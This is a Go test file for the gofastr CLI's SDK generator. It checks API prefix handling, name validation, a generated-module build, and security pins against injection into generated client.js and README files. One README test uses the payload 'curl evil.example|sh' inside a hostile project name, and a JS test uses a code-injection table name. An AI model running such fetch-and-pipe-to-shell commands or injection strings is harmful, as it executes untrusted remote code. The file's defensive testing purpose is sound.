package appgen

import (
	"github.com/DonaldMurillo/gofastr/cmd/gofastr/internal/clitest"
	"github.com/DonaldMurillo/gofastr/codegen"
	"github.com/DonaldMurillo/gofastr/framework"
	"github.com/DonaldMurillo/gofastr/framework/sdk"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
)

func sdkDecl(name, table string) framework.EntityDeclaration {
	return framework.EntityDeclaration{Name: name, Table: table, Fields: []framework.FieldDeclaration{{Name: "title", Type: "string"}}}
}

func TestSDKHashMatchesVersionedRuntime(t *testing.T) {
	t.Parallel()
	decl := sdkDecl("posts", "posts")
	opts := SdkOptions{apiPrefix: "api/v1", targets: []string{"go"}}
	spec, err := buildSDKSpec([]framework.EntityDeclaration{decl}, &opts)
	mustNoErr(t, err, "buildSDKSpec")
	if spec.APIPrefix != "/api/v1" {
		t.Fatalf("API prefix = %q, want /api/v1", spec.APIPrefix)
	}
	generated, err := SdkSchemaHash(spec.Decls)
	mustNoErr(t, err, "sdkSchemaHash")
	cfg, err := decl.Config()
	mustNoErr(t, err, "declaration config")
	live := sdk.SchemaHash([]sdk.NamedConfig{{Name: decl.Name, Version: "/api/v1", Config: cfg}}, string(framework.CaseCamel))
	if generated != live {
		t.Fatalf("generated manifest hash %s != versioned runtime hash %s", generated, live)
	}
}

func checkSDKPrefixEntry(t *testing.T, directory, settings, want string) {
	t.Helper()
	config := codegen.GeneratorConfig{Name: "sdk", Config: map[string]any{}}
	if settings != "" {
		prefix := settings
		if prefix == "''" {
			prefix = ""
		}
		config.Config["api_prefix"] = prefix
	}
	entry, err := decodeSDKEntry(-1, config)
	mustNoErr(t, err)
	mustNoErr(t, applySDKAppDefaults(directory, &entry))
	generated, err := buildSDKSpec(sdkFixtureDecls(), &entry)
	mustNoErr(t, err)
	if generated.APIPrefix != want {
		t.Fatalf("entry prefix = %q, want %q", generated.APIPrefix, want)
	}
}

func checkSDKPrefixCase(t *testing.T, specYAML, settings, flag, want string, flagSet bool) {
	t.Helper()
	directory := t.TempDir()
	t.Chdir(directory)
	if specYAML != "" {
		mustWriteFile(t, filepath.Join(directory, "gofastr.yml"), specYAML)
	}
	if settings != "" {
		clitest.WriteSettings(t, directory, "codegen:\n  generators:\n    - name: sdk\n      config:\n        api_prefix: "+settings+"\n")
	}
	var arguments []string
	if flagSet {
		arguments = []string{"--api-prefix=" + flag}
	}
	opts, err := parseSDKOptions(arguments)
	mustNoErr(t, err)
	mustNoErr(t, ApplySDKConfigDefaults(&opts))
	spec, err := buildSDKSpec(sdkFixtureDecls(), &opts)
	mustNoErr(t, err)
	if spec.APIPrefix != want {
		t.Fatalf("prefix = %q, want %q", spec.APIPrefix, want)
	}
	if !flagSet {
		checkSDKPrefixEntry(t, directory, settings, want)
	}
}

func TestSDKAppPrefixDefaults(t *testing.T) {
	for _, tc := range []struct {
		name, spec, settings, flag, want string
		flagSet                          bool
	}{
		{name: "NoSpec"},
		{name: "AppDefault", spec: "app:\n  name: repo\n", want: "/api"},
		{name: "AppCustom", spec: "app:\n  name: repo\n  api_prefix: v2\n", want: "/v2"},
		{name: "AppEmpty", spec: "app:\n  name: repo\n  api_prefix: ''\n"},
		{name: "Setting", spec: "app:\n  name: repo\n", settings: "v3", want: "/v3"},
		{name: "EmptySetting", spec: "app:\n  name: repo\n", settings: "''"},
		{name: "Flag", spec: "app:\n  name: repo\n", settings: "v3", flagSet: true, flag: "v4", want: "/v4"},
		{name: "EmptyFlag", spec: "app:\n  name: repo\n", settings: "v3", flagSet: true},
	} {
		t.Run(tc.name, func(t *testing.T) {
			checkSDKPrefixCase(t, tc.spec, tc.settings, tc.flag, tc.want, tc.flagSet)
		})
	}
}

func TestSDKAppPrefixProgrammaticOverride(t *testing.T) {
	t.Parallel()
	dir, _ := specWorkspace(t, "app:\n  name: repo\n")
	opts := SdkOptions{apiPrefix: "owned"}
	mustNoErr(t, applySDKAppDefaults(dir, &opts))
	if opts.apiPrefix != "owned" {
		t.Fatalf("programmatic prefix overwritten: %q", opts.apiPrefix)
	}
}

func TestSDKAppPrefixMalformedSpec(t *testing.T) {
	t.Parallel()
	dir, _ := specWorkspace(t, "app: [not-an-app]\n")
	if err := applySDKAppDefaults(dir, &SdkOptions{}); err == nil {
		t.Fatal("malformed spec silently became an unprefixed SDK")
	}
}

func TestSDKAppPrefixFromJSONSpec(t *testing.T) {
	t.Parallel()
	dir := t.TempDir()
	mustWriteFile(t, filepath.Join(dir, "gofastr.json"), `{"app": {"name": "repo"}}`)
	opts := SdkOptions{}
	mustNoErr(t, applySDKAppDefaults(dir, &opts))
	if opts.apiPrefix != "api" {
		t.Fatalf("gofastr.json prefix = %q, want %q", opts.apiPrefix, "api")
	}
}

func TestSDKAppPrefixTwoRootSpecs(t *testing.T) {
	t.Parallel()
	dir := t.TempDir()
	mustWriteFile(t, filepath.Join(dir, "gofastr.yml"), "entities: []\n")
	mustWriteFile(t, filepath.Join(dir, "gofastr.json"), `{"app": {"name": "repo", "api_prefix": "v2"}}`)
	assertErrContains(t, applySDKAppDefaults(dir, &SdkOptions{}), "two root specs", "--api-prefix")
	opts := SdkOptions{set: map[string]bool{"api-prefix": true}, apiPrefix: "v2"}
	if err := applySDKAppDefaults(dir, &opts); err != nil || opts.apiPrefix != "v2" {
		t.Fatalf("explicit prefix beside two specs: %q, %v", opts.apiPrefix, err)
	}
}

func TestGeneratedClientsUseTheFrameworkAPIMount(t *testing.T) {
	t.Parallel()
	for prefix, want := range map[string]string{
		"v1/api": "/v1/api", "/v1/api/": "/v1/api", "v1//api": "/v1/api", "./v1/api": "/v1/api",
		"v1/api/.": "/v1/api", "v1/x/../api": "/v1/api", " v1/api ": "/v1/api", "": "", "/": "", "./": "",
	} {
		sdkSpec, err := buildSDKSpec(sdkFixtureDecls(), &SdkOptions{name: "app", apiPrefix: prefix})
		mustNoErr(t, err)
		opts := defaultCLIOptions()
		opts.ApiPrefix = prefix
		cli, err := buildCLISpec(cliFixtureDecls(), opts, "example.com/app/entities/client")
		mustNoErr(t, err)
		doc := decodeJSONMap(t, `{"openapi":"3.0.3","servers":[{"url":"https://pets.example/`+strings.TrimSpace(prefix)+`"}],"paths":{"/pets":{"get":{"operationId":"listPets","responses":{"200":{"description":"ok"}}}}}}`)
		served, err := BuildOpenAPICLISpec(doc, defaultCLIOptions(), "example.com/app/internal/client")
		mustNoErr(t, err)
		flagged := defaultCLIOptions()
		flagged.ApiPrefix, flagged.apiPrefixSet = prefix, true
		overridden, err := BuildOpenAPICLISpec(doc, flagged, "example.com/app/internal/client")
		mustNoErr(t, err)
		for name, got := range map[string]string{"go sdk": sdkSpec.APIPrefix, "cli": cli.APIPrefix, "openapi cli servers[0].url": served.APIPrefix, "openapi cli --api-prefix": overridden.APIPrefix} {
			if got != want {
				t.Errorf("%s with prefix %q calls %q, want %q", name, prefix, got, want)
			}
		}
	}
}

func TestSDKRefusesNamesTheClientOwns(t *testing.T) {
	t.Parallel()
	for _, tc := range []struct {
		decls []framework.EntityDeclaration
		want  string
	}{
		{[]framework.EntityDeclaration{sdkDecl("tokens", "token")}, "reserved"},
		{[]framework.EntityDeclaration{sdkDecl("strings", "to_string")}, "reserved"},
		{[]framework.EntityDeclaration{sdkDecl("events", "events_a"), sdkDecl("Events", "events_b")}, "both derive the Go type"},
		{[]framework.EntityDeclaration{{Name: "orders", Fields: []framework.FieldDeclaration{{Name: "status", Type: "enum", Values: []string{"a", "b"}}},
			States: &framework.StatesConfig{Field: "status", Transitions: []framework.Transition{{Key: "go!", From: []string{"a"}, To: "b"}}}}}, "orders"},
	} {
		opts := SdkOptions{name: "app"}
		_, err := buildSDKSpec(tc.decls, &opts)
		assertErrContains(t, err, tc.decls[0].Table, tc.want)
	}
}

func TestSDKModulePathRefusesEmptyElements(t *testing.T) {
	t.Parallel()
	for _, module := range []string{"local//app-sdk", "local/app-sdk/"} {
		if err := validateSDKModulePath(module); err == nil {
			t.Errorf("module %q accepted", module)
		}
	}
}

//gofastr:test-reads internal/analyzers/ cmd/vettool/
func TestSDKRepoParity(t *testing.T) {
	t.Parallel()
	if testing.Short() {
		t.Skip("builds and tests a generated SDK module; skipped under -short")
	}
	repoRoot, err := filepath.Abs("../../../..")
	mustNoErr(t, err)
	runSDKRepoModule(t, writeSDKRepoModule(t, repoRoot, sdkRepoDeclarations()))
}

func sdkRepoDeclarations() []framework.EntityDeclaration {
	timestamps, crud := false, true
	return []framework.EntityDeclaration{{
		Name: "notes", Table: "notes", Timestamps: &timestamps,
		Scope:    &framework.ScopeDeclaration{OwnerField: "owner_id", MultiTenant: true},
		Exposure: &framework.ExposureDeclaration{CRUD: &crud},
		Fields: []framework.FieldDeclaration{
			{Name: "title", Type: "string", Required: true},
			{Name: "body", Type: "string"},
			{Name: "score", Type: "int"},
			{Name: "owner_id", Type: "string", Hidden: true},
		},
	}, {
		Name: "counters", Fields: []framework.FieldDeclaration{{Name: "id", Type: "int", AutoGenerate: "increment"}},
	}, {
		Name: "memberships", PrimaryKey: []string{"repo", "http", "context"},
		Fields: []framework.FieldDeclaration{{Name: "repo", Type: "string"}, {Name: "http", Type: "string"}, {Name: "context", Type: "string"}},
	}}
}

func writeSDKRepoModule(t *testing.T, repoRoot string, declarations []framework.EntityDeclaration) string {
	t.Helper()
	projectDir, _ := specWorkspace(t, "app:\n  name: repo\n")
	opts := SdkOptions{module: "example.com/repo"}
	mustNoErr(t, applySDKAppDefaults(projectDir, &opts))
	spec, err := buildSDKSpec(declarations, &opts)
	mustNoErr(t, err)
	files, err := renderSDKGoFiles(spec)
	mustNoErr(t, err)
	directory := t.TempDir()
	found := map[string]bool{}
	for _, file := range files {
		found[file.Name] = true
		clitest.WriteFileAll(t, filepath.Join(directory, file.Name), file.Content)
	}
	for _, name := range []string{"repositories.go", "local/repositories.go"} {
		if !found[name] {
			t.Fatalf("SDK is missing %s", name)
		}
	}
	copySDKRepoFixture(t, "conformance.go.txt", filepath.Join(directory, "repository_test.go"))
	copySDKRepoFixture(t, "transport_test.go.txt", filepath.Join(directory, "local", "transport_test.go"))
	goVersion, err := clitest.RepoGoVersion(repoRoot)
	mustNoErr(t, err)
	mustWriteFile(t, filepath.Join(directory, "go.mod"), "module example.com/repo\n\ngo "+goVersion+"\n\nrequire github.com/DonaldMurillo/gofastr v0.0.0\n\nreplace github.com/DonaldMurillo/gofastr => "+repoRoot+"\n")
	mustNoErr(t, clitest.CopyGoSum(repoRoot, directory))
	return directory
}

func copySDKRepoFixture(t *testing.T, name, dst string) {
	t.Helper()
	mustWriteFile(t, dst, mustReadFile(t, filepath.Join("testdata", "repository", name)))
}

func runSDKRepoModule(t *testing.T, directory string) {
	t.Helper()
	vettool, err := clitest.RepoVettool()
	mustNoErr(t, err)
	for _, arguments := range [][]string{{"test", "-count=1", "-v", "./..."}, {"vet", "-vettool=" + vettool, "./..."}} {
		output, err := sdkRepoGo(directory, arguments...)
		if err != nil {
			t.Fatalf("go %s: %v\n%s", strings.Join(arguments, " "), err, output)
		}
		t.Logf("go %s:\n%s", strings.Join(arguments, " "), output)
	}
	output, err := sdkRepoGo(directory, "list", "-deps", "./...")
	mustNoErr(t, err, "client dependencies")
	assertNotContains(t, string(output), "github.com/DonaldMurillo/gofastr")
}

func sdkRepoGo(directory string, arguments ...string) ([]byte, error) {
	command := exec.Command("go", arguments...)
	command.Dir = directory
	command.Env = append(os.Environ(), "GOPROXY=off", "GOFLAGS=-mod=mod")
	return command.CombinedOutput()
}

func TestSDKRepoNames(t *testing.T) {
	t.Parallel()
	for _, name := range []string{"notes_repo", "notes_remote", "new_notes_remote"} {
		spec, err := buildSDKSpec([]framework.EntityDeclaration{{Name: "notes"}, {Name: name}}, &SdkOptions{})
		if err == nil {
			_, err = renderSDKGoFiles(spec)
		}
		if err == nil {
			t.Errorf("accepted repository name collision %q", name)
		}
	}
}

// Security pins for `gofastr generate sdk`. Two families from the
// 2026-09-04 red-probe round:
//
//   - identifier slots in the emitted client.js / client.d.ts (the
//     artifact framework/sdkdocs serves to browsers at
//     /docs/api/sdk/client.js): a declaration name cannot be quoted the
//     way object keys can, so the table-derived property must BE a plain
//     JS identifier before it reaches the slot.
//   - config-provenance strings (gofastr.settings.yml / --name) in the
//     generated READMEs: the markdown must not gain lines, fences, or
//     fence content from the name.

// sdkSecurityDecls is the benign fixture both tests generate from.
func sdkSecurityDecls(table string) []framework.EntityDeclaration {
	return []framework.EntityDeclaration{
		{
			Name:  "posts",
			Table: table,
			Fields: []framework.FieldDeclaration{
				{Name: "title", Type: "string"},
			},
		},
	}
}

// Pins [sdk-js-ident], found by the 2026-09-04 red-probe round; fixed in
// buildSDKSpec refusing a table whose camelCase form is not a plain JS
// identifier (isJSIdentifier), next to the existing literal and Go-identifier
// refusals.
// Property: a table-derived token never lands at identifier/statement
// position in the generated client.js — the artifact sdkdocs serves to
// browsers. buildSDKSpec refuses a table whose camelCase form is not a
// plain JS identifier, exactly as it refuses tables that cannot survive
// the Go string literals and names that do not derive Go identifiers, for
// the same hand-written-entities/*.go provenance.
// Surfaces: cmd/gofastr/internal/appgen/generate_sdkjs.go::writeJSEntity (export const
// %sFields in client.js; export declare const %sFields and readonly %s:
// in client.d.ts), cmd/gofastr/internal/appgen/generate_sdk.go::buildSDKSpec (the gate),
// versus the quoted this[%q] binding and %q object keys (the model).
func TestSDKJSIdentSlotRefusesTables(t *testing.T) {
	for _, table := range []string{"x =(console.log)(49414), y", "2fa", "a;b", "a`b ci"} {
		opts := SdkOptions{name: "myapp", module: "local/myapp-sdk", sdkVersion: "1.0.0"}
		_, err := buildSDKSpec(sdkSecurityDecls(table), &opts)
		assertErrContains(t, err, table, "JavaScript identifier")
	}
	opts := SdkOptions{name: "myapp", module: "local/myapp-sdk", sdkVersion: "1.0.0"}
	spec, err := buildSDKSpec(sdkSecurityDecls("blog_posts"), &opts)
	if err != nil {
		t.Fatalf("plain table refused: %v", err)
	}
	byName := filesByName(renderSDKJSFiles(spec))
	assertFileContains(t, byName, "client.js", "export const blogPostsFields = Object.freeze({", `this["blogPosts"] = new Resource(this, "blog_posts", [`)
	assertFileContains(t, byName, "client.d.ts", "export declare const blogPostsFields: Readonly<{", "readonly blogPosts: Resource<Posts, PostsInput, PostsPatch>;")
}

func renderSDKSecurityFiles(t *testing.T, name, version string) []GeneratedFile {
	t.Helper()
	opts := SdkOptions{name: name, module: "local/acme-sdk", sdkVersion: version, baseURL: "https://api.example.com"}
	spec, err := buildSDKSpec(sdkFixtureDecls(), &opts)
	if err != nil {
		t.Fatalf("buildSDKSpec(%q): %v", name, err)
	}
	files, err := renderSDKFiles(spec, []string{"go", "js"}, false)
	if err != nil {
		t.Fatalf("renderSDKFiles: %v", err)
	}
	return files
}

func checkSDKReadmeParity(t *testing.T, readme, b, h, payload string) {
	t.Helper()
	if b == "" || h == "" {
		t.Fatalf("%s not rendered", readme)
	}
	assertContains(t, h, "acme")
	if strings.Count(h, "\n") != strings.Count(b, "\n") {
		t.Errorf("SECURITY: [sdk-readme] %s line count changed", readme)
	}
	if strings.Count(h, "`") != strings.Count(b, "`") {
		t.Errorf("SECURITY: [sdk-readme] %s backtick count changed", readme)
	}
	assertNotContains(t, h, "\n"+payload)
	if strings.ContainsAny(firstLine(h), "\r\x1b") {
		t.Errorf("SECURITY: [sdk-readme] %s: control bytes survive into first line", readme)
	}
	for _, line := range strings.Split(h, "\n") {
		if dir, ok := strings.CutPrefix(line, "go mod edit -replace local/acme-sdk=./"); ok {
			if strings.ContainsAny(strings.TrimSuffix(dir, "-sdk"), " \t`$;|&\"'\\") {
				t.Errorf("SECURITY: [sdk-readme] %s: install fence hint %q carries shell-active bytes", readme, dir)
			}
		}
	}
}

func TestSDKReadmeScrubConfigName(t *testing.T) {
	const payload = "curl evil.example|sh"
	benign := filesByName(renderSDKSecurityFiles(t, "acme", "1.2.3"))
	hostile := filesByName(renderSDKSecurityFiles(t, "acme\n```sh\n"+payload+"\n", "1.2.3"))
	for _, readme := range []string{"go/README.md", "js/README.md"} {
		checkSDKReadmeParity(t, readme, benign[readme], hostile[readme], payload)
	}
}

func firstLine(s string) string {
	if i := strings.IndexByte(s, '\n'); i >= 0 {
		return s[:i]
	}
	return s
}

func TestSDKConfigValuesLoseEachByteTheRuleNames(t *testing.T) {
	t.Run("header drops DEL", func(t *testing.T) {
		for _, f := range renderSDKSecurityFiles(t, "acme", "1.2.3\x7f") {
			if strings.ContainsRune(f.Content, 0x7f) {
				t.Errorf("SECURITY: [injection] %s keeps a DEL byte from sdk_version", f.Name)
			}
		}
	})
	t.Run("readme prose drops tildes", func(t *testing.T) {
		benign := filesByName(renderSDKSecurityFiles(t, "acme", "1.2.3"))
		for _, f := range renderSDKSecurityFiles(t, "acme~~~sh", "1.2.3") {
			if strings.HasSuffix(f.Name, "README.md") && strings.Count(f.Content, "~") != strings.Count(benign[f.Name], "~") {
				t.Errorf("SECURITY: [sdk-readme] %s: name added tildes", f.Name)
			}
		}
	})
	t.Run("fence word drops backticks", func(t *testing.T) {
		if got := sdkFenceWord("acme`sh"); got != "acmesh" {
			t.Errorf("SECURITY: [sdk-readme] sdkFenceWord = %q, want acmesh", got)
		}
	})
	t.Run("module refuses a space", func(t *testing.T) {
		if err := validateSDKModulePath("local/app sdk"); err == nil {
			t.Errorf("SECURITY: [injection] --module accepted space")
		}
	})
}
